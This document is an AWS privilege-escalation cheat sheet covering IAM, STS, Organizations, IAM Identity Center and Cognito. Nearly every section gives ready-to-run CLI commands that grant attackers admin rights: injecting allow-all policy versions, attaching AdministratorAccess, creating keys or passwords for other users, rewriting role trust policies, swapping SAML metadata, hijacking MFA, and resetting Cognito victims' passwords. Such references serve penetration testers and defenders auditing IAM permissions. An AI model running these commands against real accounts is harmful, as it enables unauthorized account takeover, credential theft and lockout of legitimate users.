# IAM/STS/Organizations Core Privilege Escalation

This document covers privilege escalation techniques for identity and access management services such as IAM, STS, Organizations, IAM Identity Center (SSO), and Cognito.

## IAM Policy Manipulation

### iam:CreatePolicyVersion — Policy Version Injection

**Required permissions**: `iam:CreatePolicyVersion`

Use the `--set-as-default` flag to create a new policy version that takes effect immediately, without needing `iam:SetDefaultPolicyVersion`.

```bash
# Create an all-permissions policy file
cat > /tmp/admin-policy.json << 'EOF'
{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}
EOF

# Create a new version and set it as default
aws iam create-policy-version \
  --policy-arn <target_policy_arn> \
  --policy-document file:///tmp/admin-policy.json \
  --set-as-default
```

**Result**: All entities associated with the policy immediately gain Admin permissions.

### iam:SetDefaultPolicyVersion — Policy Version Rollback

**Required permissions**: `iam:SetDefaultPolicyVersion`

Roll the policy back to a previously more permissive version.

```bash
# List policy versions
aws iam list-policy-versions --policy-arn <policy_arn>

# Set a more permissive version as default
aws iam set-default-policy-version --policy-arn <policy_arn> --version-id v2
```

### iam:AttachUserPolicy / AttachGroupPolicy / AttachRolePolicy — Attach Managed Policy

**Required permissions**: `iam:AttachUserPolicy` or `iam:AttachGroupPolicy` or `iam:AttachRolePolicy`

```bash
# Attach the Admin policy to a user
aws iam attach-user-policy --user-name <user> \
  --policy-arn "arn:aws:iam::aws:policy/AdministratorAccess"

# Attach to a group
aws iam attach-group-policy --group-name <group> \
  --policy-arn "arn:aws:iam::aws:policy/AdministratorAccess"

# Attach to a role (requires sts:AssumeRole or iam:CreateRole in combination)
aws iam attach-role-policy --role-name <role> \
  --policy-arn "arn:aws:iam::aws:policy/AdministratorAccess"
```

### iam:PutUserPolicy / PutGroupPolicy / PutRolePolicy — Add Inline Policy

**Required permissions**: The corresponding Put*Policy permission

```bash
aws iam put-user-policy --user-name <user> --policy-name privesc \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}'
```

### iam:AddUserToGroup — Add to a High-Privilege Group

**Required permissions**: `iam:AddUserToGroup`

```bash
aws iam add-user-to-group --group-name admin-group --user-name <user>
```

## IAM Credential Manipulation

### iam:CreateAccessKey — Create Keys for Other Users

**Required permissions**: `iam:CreateAccessKey` (may require `iam:DeleteAccessKey`)

```bash
aws iam create-access-key --user-name <target_user>
# If the target already has 2 keys, delete one first
aws iam delete-access-key --access-key-id <key_id> --user-name <target_user>
```

### iam:CreateLoginProfile / UpdateLoginProfile — Set Console Password

**Required permissions**: `iam:CreateLoginProfile` or `iam:UpdateLoginProfile`

```bash
# Create a login profile
aws iam create-login-profile --user-name <target_user> \
  --no-password-reset-required --password 'P@ssw0rd123!'

# Update an existing password
aws iam update-login-profile --user-name <target_user> \
  --no-password-reset-required --password 'P@ssw0rd123!'
```

**Result**: You can log directly into the target user's AWS console.

### iam:UpdateAccessKey — Reactivate a Disabled Key

**Required permissions**: `iam:UpdateAccessKey`

```bash
aws iam update-access-key --access-key-id <key_id> --status Active --user-name <user>
```

### iam:CreateServiceSpecificCredential — Service-Specific Credentials

**Required permissions**: `iam:CreateServiceSpecificCredential`

Create username/password credentials for services such as CodeCommit for the target user, which can be used to clone code repositories and obtain leaked credentials.

```bash
aws iam create-service-specific-credential \
  --user-name <target_user> \
  --service-name codecommit.amazonaws.com
```

## IAM Trust Policy Modification

### iam:UpdateAssumeRolePolicy — Modify a Role Trust Policy

**Required permissions**: `iam:UpdateAssumeRolePolicy`

```bash
cat > /tmp/trust.json << 'EOF'
{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"sts:AssumeRole","Principal":{"AWS":"<attacker_arn>"}}]}
EOF

aws iam update-assume-role-policy --role-name <high_priv_role> \
  --policy-document file:///tmp/trust.json

# Now you can impersonate the role
aws sts assume-role --role-arn arn:aws:iam::<account>:role/<high_priv_role> \
  --role-session-name privesc
```

### iam:UpdateSAMLProvider — SAML Federation Tampering

**Required permissions**: `iam:UpdateSAMLProvider`, `iam:ListSAMLProviders`

The attacker replaces the SAML IdP metadata with an IdP they control, then forges SAML assertions to impersonate any role that trusts that Provider.

```bash
# Enumerate SAML Providers
aws iam list-saml-providers
aws iam get-saml-provider --saml-provider-arn <provider_arn>

# Back up the original metadata, then replace it
aws iam update-saml-provider --saml-provider-arn <provider_arn> \
  --saml-metadata-document file:///tmp/attacker-metadata.xml

# Use a forged SAML assertion to obtain credentials
aws sts assume-role-with-saml --role-arn <role_arn> \
  --principal-arn <provider_arn> --saml-assertion <base64_assertion>
```

**Note**: During the replacement, legitimate SSO users will be unable to log in, so restore the original metadata promptly.

### iam:UpdateOpenIDConnectProviderThumbprint — OIDC Privilege Escalation

**Required permissions**: `iam:UpdateOpenIDConnectProviderThumbprint`

Add an attacker-controlled certificate thumbprint to the OIDC Provider to log in as any role that trusts that Provider.

```bash
aws iam update-open-id-connect-provider-thumbprint \
  --open-id-connect-provider-arn <arn> \
  --thumbprint-list <attacker_thumbprint>
```

## IAM MFA and Permissions Boundaries

### iam:CreateVirtualMFADevice + iam:EnableMFADevice — MFA Takeover

**Required permissions**: `iam:CreateVirtualMFADevice`, `iam:EnableMFADevice` (may require `iam:DeactivateMFADevice`)

Register an attacker-controlled MFA device for the target user, then request an MFA-authenticated session token.

```bash
# If the target already has MFA, deactivate it first
aws iam deactivate-mfa-device --user-name <target> \
  --serial-number arn:aws:iam::<account>:mfa/<device>

# Create a virtual MFA device
aws iam create-virtual-mfa-device --virtual-mfa-device-name attacker-mfa \
  --bootstrap-method Base32StringSeed --outfile /tmp/mfa-seed.txt

# Generate two consecutive TOTP codes from the seed and enable it
aws iam enable-mfa-device --user-name <target> \
  --serial-number <serial> --authentication-code1 <code1> --authentication-code2 <code2>

# Obtain an MFA-authenticated session
aws sts get-session-token --serial-number <serial> --token-code <current_code>
```

### iam:PutUserPermissionsBoundary / PutRolePermissionsBoundary

**Required permissions**: `iam:PutUserPermissionsBoundary` or `iam:PutRolePermissionsBoundary`

Set the permissions boundary to an unrestricted policy (Allow */*), removing existing restrictions.

```bash
aws iam put-user-permissions-boundary --user-name <user> \
  --permissions-boundary arn:aws:iam::<account>:policy/AllowAll
```

## STS Privilege Escalation
### sts:AssumeRole — Role Chain Privilege Escalation

**Required permissions**: The target role's trust policy allows the current entity (`sts:AssumeRole` configured on the role side)

```bash
# Enumerate roles with permissive trust policies
aws iam list-roles --query 'Roles[?AssumeRolePolicyDocument.Statement[?Principal.AWS==`*`]]'

# Assume the role
aws sts assume-role --role-arn <role_arn> --role-session-name privesc
```

**Key point**: Cross-account AssumeRole requires the attacker's account to also have `sts:AssumeRole` permission in its own policy.

### sts:AssumeRoleWithWebIdentity — Web Identity Privilege Escalation

In an EKS environment, the ServiceAccount Token is stored at `/var/run/secrets/eks.amazonaws.com/serviceaccount/token`.

```bash
aws sts assume-role-with-web-identity \
  --role-arn arn:aws:iam::<account>:role/<role_name> \
  --role-session-name eks-privesc \
  --web-identity-token file:///var/run/secrets/eks.amazonaws.com/serviceaccount/token
```

### IAM Roles Anywhere — Certificate Privilege Escalation

When the IAM Roles Anywhere trust policy does not restrict certificate attributes, any certificate issued by the trust anchor CA can be used to assume the role.

```bash
aws_signing_helper credential-process \
  --certificate client.pem --private-key client.key \
  --trust-anchor-arn <trust_anchor_arn> \
  --profile-arn <profile_arn> \
  --role-arn <high_priv_role_arn>
```

## Organizations Cross-Account Privilege Escalation

### Management Account → Member Accounts

After compromising the Organizations management account, you can directly create roles in any member account or use `OrganizationAccountAccessRole` (present by default in all accounts created through Organizations).

## IAM Identity Center (SSO) Privilege Escalation

### sso:PutInlinePolicyToPermissionSet — Inject Permission Set Policy

**Required permissions**: `sso:PutInlinePolicyToPermissionSet`, `sso:ProvisionPermissionSet`

```bash
aws sso-admin put-inline-policy-to-permission-set \
  --instance-arn <instance_arn> --permission-set-arn <ps_arn> \
  --inline-policy '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}'

aws sso-admin provision-permission-set \
  --instance-arn <instance_arn> --permission-set-arn <ps_arn> \
  --target-type ALL_PROVISIONED_ACCOUNTS
```

### sso:CreateAccountAssignment — Assign Permission Set to User

**Required permissions**: `sso:CreateAccountAssignment`

```bash
aws sso-admin create-account-assignment --instance-arn <arn> \
  --target-id <account_id> --target-type AWS_ACCOUNT \
  --permission-set-arn <ps_arn> --principal-type USER --principal-id <user_id>
```

### identitystore:CreateGroupMembership — Join a High-Privilege Group

```bash
aws identitystore create-group-membership --identity-store-id <store_id> \
  --group-id <group_id> --member-id UserId=<user_id>
```

## Cognito Privilege Escalation

### cognito-identity:SetIdentityPoolRoles — Role Hijacking

**Required permissions**: `cognito-identity:SetIdentityPoolRoles`, `iam:PassRole`

```bash
aws cognito-identity set-identity-pool-roles \
  --identity-pool-id <pool_id> --roles unauthenticated=<high_priv_role_arn>

# Obtain credentials
aws cognito-identity get-id --identity-pool-id <pool_id>
aws cognito-identity get-credentials-for-identity --identity-id <identity_id>
```

### cognito-idp:AdminSetUserPassword — User Takeover

**Required permissions**: `cognito-idp:AdminSetUserPassword`

```bash
aws cognito-idp admin-set-user-password --user-pool-id <pool_id> \
  --username <victim> --password 'NewP@ss123!' --permanent
```

### cognito-idp:AdminUpdateUserAttributes — Attribute Tampering Privilege Escalation

Modify fields such as `custom:role` in attribute-based RBAC to achieve application-layer privilege escalation.

```bash
aws cognito-idp admin-update-user-attributes --user-pool-id <pool_id> \
  --username <user> --user-attributes Name="custom:role",Value="admin"
```
